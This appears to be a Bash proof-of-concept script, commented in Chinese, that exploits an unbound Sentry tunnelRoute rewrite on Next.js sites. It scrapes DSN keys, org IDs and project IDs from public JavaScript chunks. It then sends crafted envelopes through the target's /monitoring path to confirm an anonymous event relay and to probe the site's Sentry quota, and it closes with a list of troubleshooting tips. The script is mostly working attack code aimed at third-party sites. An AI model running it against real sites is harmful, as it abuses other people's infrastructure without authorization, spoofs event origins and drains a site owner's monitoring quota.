#!/usr/bin/env bash
# =============================================================================
# Sentry Next.js tunnel 路由（@sentry/nextjs tunnelRoute）未绑定 org/project/region
#   → 匿名事件中继（open relay）+ 公开 chunk 内 DSN 三元组泄露 + 站点 org 配额状态判定
# -----------------------------------------------------------------------------
# 【前置】
#   · 目标是 Next.js 站点，且启用了 Sentry 的 tunnelRoute（next.config: sentry({ tunnelRoute: "/monitoring" })）
#   · 零账号 / 零 Cookie / 零 Turnstile；公网可达即可
#   · curl 必须 --noproxy '*'（本机有 mitm/本地代理时，134B 上游页会被改写成代理错误页 = 假阴性）
#   · 串行 ≥2.5s/请求
#
# 【原理】
#   @sentry/nextjs 的 tunnelRoute 生成一条 rewrite：
#     source: "/monitoring(/?)"
#     has: [ {query:"o", value:"(?<orgid>\\d*)"},
#            {query:"p", value:"(?<projectid>\\d*)"},
#            {query:"r", value:"(?<region>[a-z]{2})"} ]
#     destination: "https://o<orgid>.ingest.<region>.sentry.io/api/<projectid>/envelope/"
#   o/p/r 全由客户端控制、且不与站点自身 org/project 绑定 → 任何人可借该域做任意 Sentry
#   项目的上报中继（来源域名伪装成站点域）；同一入口也是判断站点 org 配额状态的门。
#
# 【判读表】
#   无参 GET             → 大页面（源站 Next 404，带 CSP/NEXT_COUNTRY）  = 基线
#   带 o&p&r GET         → 极小页（~134B）+ via: 1.1 google              = 重写生效，上游第三方
#   r=eu（Sentry 无此区）→ 500 "Internal Server Error"                   = r 被直接拼进目的主机名
#   o=1abc（非数字）     → 退回大页面 Next 404                           = 参数受正则约束，非通配
#   空 body POST         → 401 Sentry 原生错误体                         = 上游是 Sentry ingest（写入口）
#   合法 envelope POST   → 200 / 429 + x-sentry-rate-limits              = envelope 抵达站点自身 org
#   换成自家 DSN 再发    → 自家 Sentry 项目收到事件、来源域=目标域        = 匿名中继成立
#
# 【边界，别写成任意 SSRF】
#   · 目的主机被模板限定为 ingest.<2 位小写字母>.sentry.io，未观察到内网/任意主机通道
#   · Sentry ingest 是只写接口，只回吐 400/401/429 错误体，读不回任何业务数据
# =============================================================================
set -u
H="${H:-https://<host>}"
P="${TUNNEL:-/monitoring}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
G(){ curl -sk --noproxy '*' -m 20 -A "$UA" "$@"; }
OD(){ od -An -N16 -tx1 /dev/urandom | tr -d ' \n'; }

echo "== [0] 基线：无参应回源站 Next 自身 404（大页面 + CSP / NEXT_COUNTRY）"
G -D /tmp/s0.hdr -o /tmp/s0.bin -w 'HTTP %{http_code} size=%{size_download} ct=%{content_type}\n' "$H$P"
grep -iE '^(set-cookie|content-security-policy):' /tmp/s0.hdr | cut -c1-160

echo; echo "== [1] 门槛命中：o&p&r 同时给 → 应切到 ~134B 上游页（via: 1.1 google）"
G -D /tmp/s1.hdr -o /tmp/s1.bin -w 'HTTP %{http_code} size=%{size_download} ct=%{content_type}\n' "$H$P?o=1&p=1&r=us"
grep -iE '^(via|content-type):' /tmp/s1.hdr
head -c 200 /tmp/s1.bin; echo

echo; echo "== [2] 目的主机名由 r 拼接：r=eu（Sentry 无此区）应 500 Internal Server Error"
G -o /tmp/s2.bin -w 'HTTP %{http_code} size=%{size_download}\n' "$H$P?o=1&p=1&r=eu"
cat /tmp/s2.bin; echo

echo; echo "== [3] 参数受正则约束：o=1abc 应退回源站 Next 404 大页面"
G -o /tmp/s3.bin -w 'HTTP %{http_code} size=%{size_download}\n' "$H$P?o=1abc&p=1&r=us"

echo; echo "== [4] 从公开静态资源取 DSN 三元组（public key / org / project / region）"
G -o /tmp/home.html -w 'GET / -> HTTP %{http_code} size=%{size_download}\n' "$H/"
: > /tmp/dsn_hits.txt
grep -oE 'https://[0-9a-f]{32}@o[0-9]{10,}\.ingest\.[a-z]{2}\.sentry\.io/[0-9]{10,}' /tmp/home.html >> /tmp/dsn_hits.txt
grep -oE '/_next/static/[A-Za-z0-9_./~%-]+\.js' /tmp/home.html | sort -u > /tmp/chunk_urls.txt
while read -r u; do
  G -o /tmp/c.js "$H$u" || continue
  grep -hoE 'https://[0-9a-f]{32}@o[0-9]{10,}\.ingest\.[a-z]{2}\.sentry\.io/[0-9]{10,}' /tmp/c.js >> /tmp/dsn_hits.txt
done < /tmp/chunk_urls.txt
DSN=$(sort -u /tmp/dsn_hits.txt | head -1)
if [ -n "${DSN:-}" ]; then
  echo "DSN: $DSN"
  REGION=${REGION:-$(echo "$DSN" | sed -E 's#.*ingest\.([a-z]{2})\.sentry\.io.*#\1#')}
  ORG=${ORG:-$(echo "$DSN" | sed -E 's#.*@o([0-9]+)\.ingest.*#\1#')}
  PROJ=${PROJ:-$(echo "$DSN" | sed -E 's#.*sentry\.io/([0-9]+).*#\1#')}
  KEY=${KEY:-$(echo "$DSN" | sed -E 's#https://([0-9a-f]{32})@.*#\1#')}
else
  echo "未在首页/chunk 命中 DSN（可能只在特定路由 chunk）→ 拉 buildManifest 的 sortedPages 再逐个 page chunk grep"
fi
echo "ORG=${ORG:-?} PROJ=${PROJ:-?} REGION=${REGION:-?} KEY=${KEY:+<32hex 已取到>}"

echo; echo "== [5] 上游身份：空 envelope POST 应回 Sentry 原生 401 bad envelope authentication header"
if [ -n "${ORG:-}" ] && [ -n "${PROJ:-}" ]; then
  G -o /tmp/s5.bin -w 'HTTP %{http_code} size=%{size_download}\n' -X POST \
    -H 'Content-Type: application/x-sentry-envelope' --data-binary '' \
    "$H$P?o=$ORG&p=$PROJ&r=${REGION:-de}"
  cat /tmp/s5.bin; echo
else
  echo "跳过：缺 ORG/PROJ（先跑 [4]）"
fi

echo; echo "== [6] 中继/配额：带真实 public key 的合法 envelope → 200 接收 或 429 配额耗尽（两者都算抵达）"
if [ -n "${ORG:-}" ] && [ -n "${PROJ:-}" ] && [ -n "${KEY:-}" ]; then
  EV=$(OD)
  {
    printf '{"event_id":"%s","sent_at":"%s","dsn":"https://%s@o%s.ingest.%s.sentry.io/%s"}\n' "$EV" "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$KEY" "$ORG" "${REGION:-de}" "$PROJ"
    printf '{"type":"event"}\n'
    printf '{"message":"tunnel-probe-%s","level":"info","platform":"javascript"}\n' "$RANDOM"
  } > /tmp/envelope.txt
  G -D /tmp/s6.hdr -o /tmp/s6.bin -w 'HTTP %{http_code} size=%{size_download}\n' -X POST \
    -H 'Content-Type: application/x-sentry-envelope' --data-binary @/tmp/envelope.txt \
    "$H$P?o=$ORG&p=$PROJ&r=${REGION:-de}"
  grep -iE '^(via|x-sentry-rate-limits):' /tmp/s6.hdr
  cat /tmp/s6.bin; echo
else
  echo "跳过：缺 KEY（先跑 [4]）"
fi

echo; echo "== [7] 机制归因：buildManifest 的 __rewrites 应含 o/p/r 三条 query has 条件"
BM=$(grep -oE '/_next/static/[A-Za-z0-9_-]{8,}/_buildManifest\.js' /tmp/home.html | head -1)
if [ -n "${BM:-}" ]; then
  G -o /tmp/bm.js "$H$BM"
  grep -o '.\{0,320\}monitoring.\{0,160\}' /tmp/bm.js | head -3
else
  echo "未在首页拿到 buildManifest 路径（App Router 新构建可能没有 _buildManifest.js，改用 chunk 内 tunnel 路径自证）"
fi

echo; echo "== [8] 匿名中继终验（可选）：把 ORG/PROJ/KEY/REGION 换成自己 Sentry 项目的 DSN 重跑 [6]，"
echo "        自家项目 Issues 收到该事件且来源为 $H 即成立（public key 免费注册可得）。"

# =============================================================================
# 【判据细节与常见失败原因】
# 1) 所有形态都返回同一个 Next 404 大页面 → 目标没启用 tunnelRoute，或路径不同。
#    从 /_next/static/<buildId>/_buildManifest.js 的 __rewrites 里 grep 'ingest.' / 'monitoring'
#    取真实 source 路径；App Router + 新构建可能无 buildManifest，改从各 page chunk grep 'envelope'。
# 2) 带参返回 ~134B 但无 via: 1.1 google → 上游不是 Google 前置（可能自建 relay），
#    仍可用「空 body POST 是否回 Sentry 原生 {"detail":"bad envelope authentication header"}」定性。
# 3) o=1abc 也进上游 → 该实现是纯通配、没做正则约束（危害更高，但需自证目的主机可控范围）。
# 4) 只有 o 或只有 p 或只有 r → 退回源站 404 大页面；三个 has 条件需同时满足（或走只含 o&p 的第二条规则）。
# 5) POST 必须 Content-Type: application/x-sentry-envelope，body 为三行 NDJSON：
#    {"event_id":"<32hex>","sent_at":"<ISO8601>","dsn":"https://<key>@o<org>.ingest.<region>.sentry.io/<proj>"}
#    {"type":"event"}
#    {"message":"...","level":"info","platform":"javascript"}
#    用 application/json 会被上游当 SDK 上报返回 400/415。
# 6) 全超时 / 000 → 走了 mitm 代理，必须 --noproxy '*'。
# 7) DSN 一定从 /_next/static/* 取（通常不受 CF Access/WAF 保护）；不要指望从受保护的 /api 拿。
# =============================================================================